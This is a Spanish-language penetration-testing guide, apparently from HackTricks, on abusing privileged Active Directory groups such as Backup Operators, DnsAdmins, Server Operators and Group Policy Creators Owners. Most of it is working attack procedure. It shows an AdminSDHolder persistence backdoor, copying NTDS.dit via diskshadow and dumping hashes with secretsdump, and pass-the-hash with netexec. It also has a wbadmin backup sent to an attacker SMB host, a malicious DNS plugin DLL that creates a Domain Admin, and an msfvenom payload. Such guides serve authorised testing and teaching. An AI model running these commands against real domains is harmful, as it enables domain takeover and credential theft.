# <span class="translation-source-anchor" id="privileged-groups"></span>Grupos privilegiados

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="well-known-groups-with-administration-privileges"></span>Grupos conocidos con privilegios de administración

- **Administrators**
- **Domain Admins**
- **Enterprise Admins**

## Account Operators

Este grupo tiene permisos para crear cuentas y grupos que no sean administradores del dominio. Además, permite iniciar sesión localmente en el controlador de dominio (DC).

Para identificar a los miembros de este grupo, se ejecuta el siguiente comando:

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

Se permite añadir nuevos usuarios, así como iniciar sesión localmente en el DC.<sup>[[1]](#references)</sup>

Una vía condicional desde la administración de cuentas hasta el acceso de administrador local pasa por **un grupo ordinario con permisos delegados para leer la contraseña LAPS de un equipo**. Compruebe los permisos efectivos para modificar la pertenencia a ese grupo concreto, si está protegido y si una cuenta nueva o bajo su control puede incorporarse a él. Actualice el token de la cuenta antes de probar el permiso de lectura de LAPS en el equipo de destino. En el caso de Windows LAPS cifrado, el permiso de lectura en el directorio y la autorización para descifrar la contraseña son requisitos distintos; la pertenencia al grupo o a Account Operators, por sí sola, no acredita ninguno de los dos. Consulte [el alcance de Account Operators según Microsoft](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups) y [la delegación de Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory).

## <span class="translation-source-anchor" id="adminsdholder-group"></span>Grupo AdminSDHolder

La lista de control de acceso (ACL) del grupo **AdminSDHolder** es fundamental, ya que establece los permisos de todos los «grupos protegidos» de Active Directory, incluidos los grupos con privilegios elevados. Este mecanismo garantiza la seguridad de esos grupos al impedir modificaciones no autorizadas.

Un atacante podría aprovecharlo modificando la ACL del grupo **AdminSDHolder** para conceder permisos completos a un usuario estándar. Esto le daría a ese usuario control total sobre todos los grupos protegidos. Si los permisos de ese usuario se modificaran o eliminaran, se restablecerían automáticamente en el plazo de una hora debido al diseño del sistema.<sup>[[14]](#references)</sup>

La documentación reciente de Windows Server sigue considerando varios grupos integrados de operadores como objetos **protegidos** (`Account Operators`, `Backup Operators`, `Print Operators`, `Server Operators`, `Domain Admins`, `Enterprise Admins`, `Key Admins`, `Enterprise Key Admins`, etc.). El proceso **SDProp** se ejecuta en el **PDC Emulator** cada 60 minutos de forma predeterminada, establece `adminCount=1` y deshabilita la herencia en los objetos protegidos. Esto resulta útil tanto para mantener la persistencia como para detectar usuarios que tuvieron privilegios y que, tras ser eliminados de un grupo protegido, aún conservan la ACL sin herencia.<sup>[[12]](#references)</sup>

Los comandos para revisar los miembros y modificar los permisos son:

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

```powershell
# Hunt users/groups that still have adminCount=1
Get-ADObject -LDAPFilter '(adminCount=1)' -Properties adminCount,distinguishedName |
  Select-Object distinguishedName
```

Hay un script disponible para agilizar el proceso de restauración: [Invoke-ADSDPropagation.ps1](https://github.com/edemilliere/ADSI/blob/master/Invoke-ADSDPropagation.ps1).

Para obtener más detalles, visite [ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ad-recycle-bin"></span>Papelera de reciclaje de AD

La visibilidad de los objetos eliminados está controlada por los permisos efectivos del directorio; el nombre de un grupo por sí solo no demuestra que la identidad actual pueda enumerar o restaurar un objeto. La Papelera de reciclaje de AD debe haber estado habilitada antes de la eliminación para permitir una restauración completa, y la restauración también requiere Reanimate-Tombstones en la raíz del contexto de nomenclatura, permisos para cambiar el nombre y CREATE_CHILD en el contenedor de destino. La [guía de Microsoft sobre la Papelera de reciclaje](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) y las [reglas de autorización para recuperar objetos eliminados](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004) distinguen estas condiciones. Una identidad autorizada con acceso de lectura a los objetos eliminados puede inspeccionar registros que podrían revelar información confidencial:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

Esto resulta útil para **reconstruir rutas de privilegios anteriores**. Los objetos eliminados aún pueden revelar `lastKnownParent`, `memberOf`, `sIDHistory`, `adminCount`, SPN antiguos o el DN de un grupo privilegiado eliminado que otro operador podría restaurar más adelante.

Los atributos definidos por aplicaciones también pueden conservar material de credenciales antiguo mientras un objeto permanece en estado eliminado. Trátalo como una línea de investigación independiente: la identidad actual debe tener permiso para enumerar el objeto eliminado **y** leer ese atributo; el valor debe ser una credencial utilizable; y una entidad de seguridad que siga activa debe aceptarla. La pertenencia a un grupo o el nombre de una cuenta eliminada, por sí solos, no demuestran que se cumpla ninguno de esos pasos; evita mostrar los valores de las credenciales durante la enumeración rutinaria. La [documentación de Microsoft sobre la papelera de reciclaje](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) describe la conservación de atributos después de la eliminación.

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects `
  -Properties samAccountName,lastKnownParent,memberOf,sIDHistory,adminCount,servicePrincipalName |
  Select-Object samAccountName,lastKnownParent,adminCount,sIDHistory,servicePrincipalName
```

### <span class="translation-source-anchor" id="reanimating-a-deleted-account-through-delegated-acls"></span>Reanimar una cuenta eliminada mediante ACL delegadas

Un resultado `WRITE` de una herramienta de ACL para una cuenta eliminada es un indicio, no una prueba de que todos los permisos para restaurarla sean efectivos.<sup>[[18]](#references)</sup> Inspeccione directamente la ACL del objeto eliminado y `lastKnownParent`; las rutas de BloodHound pueden omitir las ACL de objetos eliminados.<sup>[[19]](#references)</sup> Una cuenta restaurada puede conservar su hash de contraseña, pero restaurarla no revela la contraseña ni concede derechos para restablecerla. La autenticación sigue requiriendo una credencial válida.<sup>[[19]](#references)</sup>

Para enumerar las cuentas eliminadas ocultas y confirmar desde Linux el derecho a reanimarlas, use `bloodyAD` con los controles LDAP para objetos reciclados y enlaces desactivados. Después, restaure la cuenta elegida mediante su `sAMAccountName`. Sustituya el dominio, el host y la identidad del ejemplo por los del entorno evaluado; verifique el DN de destino y `lastKnownParent` antes de realizar la escritura.<sup>[[19]](#references)</sup>

```bash
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get writable
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get object 'DC=example,DC=local' --attr nTSecurityDescriptor --resolve-sd | grep -i Reanimate-Tombstones
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065 --base 'CN=Deleted Objects,DC=example,DC=local' --filter '(sAMAccountName=*)' --attr sAMAccountName,lastKnownParent,objectSid
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' set restore target.user
```

### <span class="translation-source-anchor" id="domain-controller-access"></span>Acceso al controlador de dominio

El acceso a los archivos del controlador de dominio está restringido a menos que el usuario pertenezca al grupo `Server Operators`, lo que cambia el nivel de acceso.

### <span class="translation-source-anchor" id="privilege-escalation"></span>Escalada de privilegios

Con `PsService` o `sc` de Sysinternals, se pueden inspeccionar y modificar los permisos de los servicios. El grupo `Server Operators`, por ejemplo, tiene control total sobre determinados servicios, lo que permite ejecutar comandos arbitrarios y escalar privilegios:<sup>[[1]](#references)</sup>

```cmd
C:\> .\PsService.exe security AppReadiness
```

Este comando revela que `Server Operators` tienen acceso completo, lo que permite manipular servicios para obtener privilegios elevados.

## <span class="translation-source-anchor" id="backup-operators"></span>Operadores de copia de seguridad

La pertenencia a `Backup Operators` puede otorgar `SeBackupPrivilege` y `SeRestorePrivilege` en un host, según su política local y la sesión de inicio de sesión. Compruebe el **token efectivo del proceso que ejecuta los comandos** con `whoami /groups` y `whoami /priv`: la pertenencia al grupo por sí sola no demuestra que `SeBackupPrivilege` esté presente y habilitado. Si el privilegio está presente pero deshabilitado, puede habilitarse en ese token; si está ausente o se ha eliminado, estas operaciones de copia de seguridad no pueden utilizarlo. `SeBackupPrivilege` permite **lecturas** protegidas mediante API que admiten operaciones de copia de seguridad (por ejemplo, `FILE_FLAG_BACKUP_SEMANTICS` o `robocopy /B`); `SeRestorePrivilege` es un privilegio independiente para operaciones de restauración y escritura. Los listados de directorios y las copias ordinarias no utilizan necesariamente la semántica de copia de seguridad.<sup>[[1]](#references)</sup>

Para enumerar los miembros del grupo, ejecute:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### <span class="translation-source-anchor" id="local-attack"></span>Ataque local

En un equipo donde el token efectivo tiene `SeBackupPrivilege`, la siguiente copia que utiliza el modo de copia de seguridad puede leer un archivo protegido:

1. Importa las bibliotecas necesarias:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. Si el privilegio está presente pero deshabilitado, habilítalo y verifica su estado en este proceso:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. Copia un archivo de un directorio restringido, por ejemplo:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### <span class="translation-source-anchor" id="ad-attack"></span>Ataque a AD

`NTDS.dit` es la base de datos de Active Directory en un **controlador de dominio (DC)**. Para acceder a esta ruta se necesita un token adecuado en el DC y acceso al volumen que contiene la base de datos; pertenecer al grupo Backup Operators en otro equipo no otorga acceso a un DC concreto. Una base de datos en uso suele estar bloqueada, por lo que debe utilizarse una copia de sombra accesible u otro mecanismo de copia de seguridad antes de copiarla. La creación o exposición de una copia de sombra también depende de la configuración de VSS del host y de los permisos de quien realiza la operación. El ejemplo siguiente presupone que el DC almacena `NTDS.dit` en `C:`, dentro de `\Windows\NTDS`; ajuste el volumen y la ruta si no es así.

#### <span class="translation-source-anchor" id="using-diskshadowexe"></span>Uso de diskshadow.exe

1. Si está permitido, cree y exponga una copia de sombra de la unidad `C:` del DC como `F:`:

```cmd
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

2. Copia `NTDS.dit` desde la copia sombra:

```cmd
mkdir C:\Tools
Copy-FileSeBackupPrivilege F:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

Como alternativa, usa `robocopy` para copiar archivos:

```cmd
robocopy /B F:\Windows\NTDS C:\Tools ntds.dit
```

3. Guarda el hive `SYSTEM` del DC para su extracción sin conexión. `SAM` es la base de datos de cuentas locales en los sistemas miembro; el hive `SAM` de un DC no sustituye a `NTDS.dit` ni es una fuente del hash de la cuenta Administrator del dominio:

```cmd
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```

4. Transfiere `ntds.dit` y `SYSTEM.SAV` al equipo de análisis y extrae los hashes de las cuentas del dominio. En cambio, una copia guardada del registro `SAM` de un sistema miembro, junto con su copia correspondiente de `SYSTEM`, permite obtener los hashes de las cuentas locales:

```shell-session
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

5. Si se recuperó un hash del administrador del **dominio** de `NTDS.dit`, se puede probar si permite la autenticación en el dominio. Un hash del administrador local obtenido de `SAM.SAV` es una credencial distinta y no permite autenticarse como administrador del dominio.<sup>[[11]](#references)</sup>

```bash
# Use the recovered domain Administrator NT hash to authenticate without the cleartext password
netexec winrm <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> -x "whoami"

# Or execute via SMB using an exec method
netexec smb <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> --exec-method smbexec -x cmd
```

#### <span class="translation-source-anchor" id="using-wbadminexe"></span>Uso de wbadmin.exe

1. Configura un sistema de archivos NTFS para el servidor SMB en la máquina del atacante y almacena en caché las credenciales SMB en la máquina objetivo.
2. Usa `wbadmin.exe` para realizar una copia de seguridad del sistema y extraer `NTDS.dit`:
   ```cmd
   net use X: \\<AttackIP>\sharename /user:smbuser password
   echo "Y" | wbadmin start backup -backuptarget:\\<AttackIP>\sharename -include:c:\windows\ntds
   wbadmin get versions
   echo "Y" | wbadmin start recovery -version:<date-time> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
   ```

Para ver una demostración práctica, consulte el [VIDEO DE DEMOSTRACIÓN CON IPPSEC](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610s).

## DnsAdmins

Los miembros del grupo **DnsAdmins** pueden aprovechar sus privilegios para cargar una DLL arbitraria con privilegios de SYSTEM en un servidor DNS, que a menudo está alojado en controladores de dominio. Esta capacidad ofrece un importante potencial de explotación.

Para enumerar los miembros del grupo DnsAdmins, utilice:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

### <span class="translation-source-anchor" id="execute-arbitrary-dll-cve202140469"></span>Ejecutar una DLL arbitraria (CVE‑2021‑40469)

> [!NOTE]
> Esta vulnerabilidad permite ejecutar código arbitrario con privilegios de SYSTEM en el servicio DNS (normalmente dentro de los DC). Este problema se corrigió en 2021.

Los miembros pueden hacer que el servidor DNS cargue una DLL arbitraria (ya sea localmente o desde un recurso compartido remoto) mediante comandos como:

```bash
dnscmd [dc.computername] /config /serverlevelplugindll c:\path\to\DNSAdmin-DLL.dll
dnscmd [dc.computername] /config /serverlevelplugindll \\1.2.3.4\share\DNSAdmin-DLL.dll
An attacker could modify the DLL to add a user to the Domain Admins group or execute other commands with SYSTEM privileges. Example DLL modification and msfvenom usage:

# If dnscmd is not installed run from aprivileged PowerShell session:
Install-WindowsFeature -Name RSAT-DNS-Server -IncludeManagementTools
```

```c
// Modify DLL to add user
DWORD WINAPI DnsPluginInitialize(PVOID pDnsAllocateFunction, PVOID pDnsFreeFunction)
{
    system("C:\\Windows\\System32\\net.exe user Hacker T0T4llyrAndOm... /add /domain");
    system("C:\\Windows\\System32\\net.exe group \"Domain Admins\" Hacker /add /domain");
}
```

```bash
// Generate DLL with msfvenom
msfvenom -p windows/x64/exec cmd='net group "domain admins" <username> /add /domain' -f dll -o adduser.dll
```

Es necesario reiniciar el servicio DNS (lo que puede requerir permisos adicionales) para que se cargue la DLL:

```csharp
sc.exe \\dc01 stop dns
sc.exe \\dc01 start dns
```

Para obtener más detalles sobre este vector de ataque, consulta ired.team.

#### Mimilib.dll

También es posible usar mimilib.dll para ejecutar comandos si se modifica para que ejecute comandos específicos o abra shells inversas. [Consulta esta publicación](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html) para obtener más información.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="wpad-record-for-mitm"></span>Registro WPAD para MitM

DnsAdmins puede manipular los registros DNS para llevar a cabo ataques de intermediario (MitM) mediante la creación de un registro WPAD después de deshabilitar la lista global de consultas bloqueadas. Se pueden usar herramientas como Responder o Inveigh para suplantar identidades y capturar el tráfico de red.

### <span class="translation-source-anchor" id="event-log-readers"></span>Lectores del registro de eventos
Los miembros pueden acceder a los registros de eventos y, potencialmente, encontrar información confidencial, como contraseñas en texto plano o detalles de la ejecución de comandos:

```bash
# Get members and search logs for sensitive information
Get-NetGroupMember -Identity "Event Log Readers" -Recurse
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
```

## Exchange Windows Permissions

Este grupo puede modificar las DACL del objeto de dominio, lo que podría otorgarle privilegios de DCSync. Las técnicas de escalada de privilegios que aprovechan este grupo se describen en detalle en el repositorio de GitHub Exchange-AD-Privesc.

```bash
# List members
Get-NetGroupMember -Identity "Exchange Windows Permissions" -Recurse
```

Si puedes actuar como miembro de este grupo, el abuso clásico consiste en conceder a una entidad de seguridad controlada por el atacante los derechos de replicación necesarios para [DCSync](dcsync.md):

```bash
Add-DomainObjectAcl -TargetIdentity "DC=testlab,DC=local" -PrincipalIdentity attacker -Rights DCSync
Get-ObjectAcl -DistinguishedName "DC=testlab,DC=local" -ResolveGUIDs | ?{$_.IdentityReference -match 'attacker'}
```

Históricamente, **PrivExchange** encadenaba el acceso a buzones de correo, la autenticación forzada de Exchange y el relay LDAP para llegar a este mismo mecanismo. Aunque esa vía de relay esté mitigada, la pertenencia directa a `Exchange Windows Permissions` o el control de un servidor Exchange siguen siendo vías de gran valor para obtener derechos de replicación del dominio.

## <span class="translation-source-anchor" id="hyper-v-administrators"></span>Administradores de Hyper-V

Los administradores de Hyper-V tienen acceso completo a Hyper-V, lo que puede aprovecharse para tomar el control de controladores de dominio virtualizados. Esto incluye clonar controladores de dominio en funcionamiento y extraer hashes NTLM del archivo NTDS.dit.

### <span class="translation-source-anchor" id="exploitation-example"></span>Ejemplo de explotación

En la práctica, el abuso suele consistir en obtener **acceso sin conexión a los discos y puntos de control de los controladores de dominio**, en lugar de recurrir a antiguas técnicas de escalada local de privilegios en el host. Con acceso al host de Hyper-V, un operador puede crear un punto de control o exportar un controlador de dominio virtualizado, montar el VHDX y extraer `NTDS.dit`, `SYSTEM` y otros secretos sin tocar LSASS dentro de la máquina virtual:

```bash
# Host-side enumeration
Get-VM
Get-VHD -VMId <vm-guid>

# After exporting or checkpointing the DC, mount the disk read-only
Mount-VHD -Path 'C:\HyperV\Virtual Hard Disks\DC01.vhdx' -ReadOnly
```

A partir de ahí, reutiliza el procedimiento de `Backup Operators` para copiar `Windows\NTDS\ntds.dit` y los archivos de registro sin conexión. Procedimiento relacionado con archivos de copia de seguridad:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

## Group Policy Creators Owners	

Este grupo permite a sus miembros crear directivas de grupo en el dominio. Sin embargo, sus miembros no pueden aplicar directivas de grupo a usuarios o grupos ni editar GPO existentes.

El matiz importante es que el **creador se convierte en propietario de la nueva GPO** y, por lo general, obtiene suficientes permisos para editarla después. Esto significa que este grupo resulta interesante cuando puedes:

- crear una GPO maliciosa y convencer a un administrador de que la vincule a una OU o un dominio objetivo
- editar una GPO que creaste y que ya está vinculada a algún lugar útil
- aprovechar otro permiso delegado que te permita vincular GPO, mientras que este grupo te proporciona los permisos para editarlas

En la práctica, el abuso suele consistir en añadir una **tarea inmediata**, un **script de inicio**, un cambio en la **pertenencia al grupo de administradores locales** o en la **asignación de derechos de usuario** mediante archivos de directivas respaldados por SYSVOL.<sup>[[3]](#references)[[4]](#references)[[13]](#references)[[16]](#references)</sup>

```bash
# Example with SharpGPOAbuse: add an immediate task that executes as SYSTEM
SharpGPOAbuse.exe --AddImmediateTask --TaskName "HT-Task" --Author TESTLAB\\Administrator --Command "cmd.exe" --Arguments "/c whoami > C:\\Windows\\Temp\\gpo.txt" --GPOName "Security Update"
```

Si se edita la GPO manualmente a través de `SYSVOL`, recuerda que el cambio por sí solo no basta: también deben actualizarse `versionNumber`, `GPT.ini` y, en ocasiones, `gPCMachineExtensionNames`; de lo contrario, los clientes ignorarán la actualización de la directiva.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="organization-management"></span>Administración de la organización

En entornos donde está implementado **Microsoft Exchange**, un grupo especial llamado **Organization Management** tiene capacidades importantes. Este grupo tiene privilegios para **acceder a los buzones de todos los usuarios del dominio** y mantiene el **control total sobre la unidad organizativa (OU) 'Microsoft Exchange Security Groups'**. Este control incluye el grupo **`Exchange Windows Permissions`**, que puede aprovecharse para escalar privilegios.

### <span class="translation-source-anchor" id="privilege-exploitation-and-commands"></span>Explotación de privilegios y comandos

#### <span class="translation-source-anchor" id="print-operators"></span>Operadores de impresión

Los miembros del grupo **Print Operators** tienen varios privilegios, entre ellos **`SeLoadDriverPrivilege`**, que les permite **iniciar sesión localmente en un controlador de dominio**, apagarlo y administrar impresoras. Para aprovechar estos privilegios, especialmente si **`SeLoadDriverPrivilege`** no aparece en un contexto sin elevación de privilegios, es necesario eludir el Control de cuentas de usuario (UAC).<sup>[[1]](#references)</sup>

Para enumerar los miembros de este grupo, se utiliza el siguiente comando de PowerShell:

```bash
Get-NetGroupMember -Identity "Print Operators" -Recurse
```

En los controladores de dominio, este grupo es peligroso porque la directiva predeterminada de los controladores de dominio concede **`SeLoadDriverPrivilege`** a `Print Operators`. Si obtienes un token elevado de un miembro de este grupo, puedes habilitar el privilegio y cargar un controlador firmado pero vulnerable para pasar al kernel o a SYSTEM.<sup>[[2]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)[[17]](#references)</sup> Para obtener información sobre el manejo de tokens, consulta [Tokens de acceso](../windows-local-privilege-escalation/access-tokens.md).

#### <span class="translation-source-anchor" id="remote-desktop-users"></span>Usuarios de Escritorio remoto

Los miembros de este grupo tienen acceso a los equipos mediante el Protocolo de Escritorio remoto (RDP). Para enumerar a estos miembros, se pueden usar comandos de PowerShell:

```bash
Get-NetGroupMember -Identity "Remote Desktop Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Desktop Users"
```

Puede encontrar información más detallada sobre la explotación de RDP en recursos especializados de pentesting.

#### <span class="translation-source-anchor" id="remote-management-users"></span>Usuarios de administración remota

Los miembros pueden acceder a equipos mediante **Windows Remote Management (WinRM)**. Para enumerar a estos miembros, se utiliza lo siguiente:

```bash
Get-NetGroupMember -Identity "Remote Management Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Management Users"
```

Para las técnicas de explotación relacionadas con **WinRM**, se debe consultar la documentación específica.

#### <span class="translation-source-anchor" id="server-operators"></span>Operadores de servidores

Este grupo tiene permisos para realizar diversas tareas de configuración en los controladores de dominio, como crear y restaurar copias de seguridad, cambiar la hora del sistema y apagarlo.<sup>[[1]](#references)</sup> Para enumerar sus miembros, se proporciona el siguiente comando:

```bash
Get-NetGroupMember -Identity "Server Operators" -Recurse
```

En los controladores de dominio, los miembros de `Server Operators` suelen heredar suficientes permisos para **reconfigurar o iniciar/detener servicios** y también reciben `SeBackupPrivilege`/`SeRestorePrivilege` a través de la directiva predeterminada de los controladores de dominio. En la práctica, esto los convierte en un puente entre el **abuso del control de servicios** y la **extracción de NTDS**:

```cmd
sc.exe \\dc01 query
sc.exe \\dc01 qc <service>
.\PsService.exe security <service>
```

Que no se puedan enumerar los servicios no descarta el acceso a un **servicio conocido**. El Administrador de control de servicios comprueba `SC_MANAGER_ENUMERATE_SERVICE` para la enumeración por separado de `SC_MANAGER_CONNECT`; al abrir un servicio por su nombre, comprueba los permisos propios de ese servicio, incluidos `SERVICE_CHANGE_CONFIG` y `SERVICE_START`. Revise el token efectivo y la ACL de ese servicio aunque falle una consulta general con `sc.exe query`. Los permisos de configuración por sí solos solo indican una posibilidad: la identidad con la que se ejecuta el servicio, los permisos para iniciarlo y detenerlo, y la existencia de un desencadenador utilizable siguen determinando si es posible una transición a privilegios superiores. Consulte la [referencia de Microsoft sobre los derechos de acceso a los servicios](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Si la ACL de un servicio concede a este grupo permisos para modificarlo e iniciarlo, configure el servicio para que ejecute un comando arbitrario, inícielo como `LocalSystem` y después restaure el `binPath` original. Si el control de servicios está restringido, recurra a las técnicas de `Backup Operators` descritas anteriormente para copiar `NTDS.dit`.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [ired.team – Cuentas privilegiadas y privilegios de token](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [2] [Tarlogic – Abuso de SeLoadDriverPrivilege para la escalada de privilegios](https://www.tarlogic.com/en/blog/abusing-seloaddriverprivilege-for-privilege-escalation/)
- [3] [harmj0y – Abuso de los permisos de GPO](https://blog.harmj0y.net/redteaming/abusing-gpo-permissions/)
- [4] [rastamouse – Abuso de GPO, parte 1 (Internet Archive)](https://web.archive.org/web/20190416075109/https://rastamouse.me/2019/01/gpo-abuse-part-1/)
- [5] [killswitch-GUI – HotLoad-Driver (ntloaddriver.cpp)](https://github.com/killswitch-GUI/HotLoad-Driver/blob/master/NtLoadDriver/EXE/NtLoadDriver-C%2B%2B/ntloaddriver.cpp#L13)
- [6] [tandasat – ExploitCapcom](https://github.com/tandasat/ExploitCapcom)
- [7] [TarlogicSecurity – EoPLoadDriver (eoploaddriver.cpp)](https://github.com/TarlogicSecurity/EoPLoadDriver/blob/master/eoploaddriver.cpp)
- [8] [FuzzySecurity – Capcom-Rootkit (Capcom.sys)](https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys)
- [9] [SpecterOps – Guía de GPO y OU para equipos rojos](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e)
- [10] [Microsoft Learn – Función ZwLoadDriver](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver)
- [11] [HTB: Baby — LDAP anónimo → Password spray → SeBackupPrivilege → Administrador de dominio](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)
- [12] [Microsoft Learn – Apéndice C: Cuentas y grupos protegidos en Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)
- [13] [WithSecure Labs – SharpGPOAbuse](https://labs.withsecure.com/tools/sharpgpoabuse)
- [14] [ired.team – Cómo abusar de AdminSDHolder e instalar una puerta trasera para mantener la persistencia como administrador de dominio](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [15] [Lab of a Penetration Tester – Abuso del privilegio DnsAdmins para escalar privilegios en Active Directory](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)
- [16] [BloodHound – Información sobre el abuso de la relación GenericAll](https://bloodhound.specterops.io/resources/edges/generic-all)
- [17] [Undocumented NT Internals – Función NtLoadDriver (Internet Archive)](https://web.archive.org/web/20200313000124/http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FExecutable%20Images%2FNtLoadDriver.html)
- [18] [MS-ADTS - Reglas de autorización para recuperar objetos eliminados](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)
- [19] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../banners/hacktricks-training.md}}
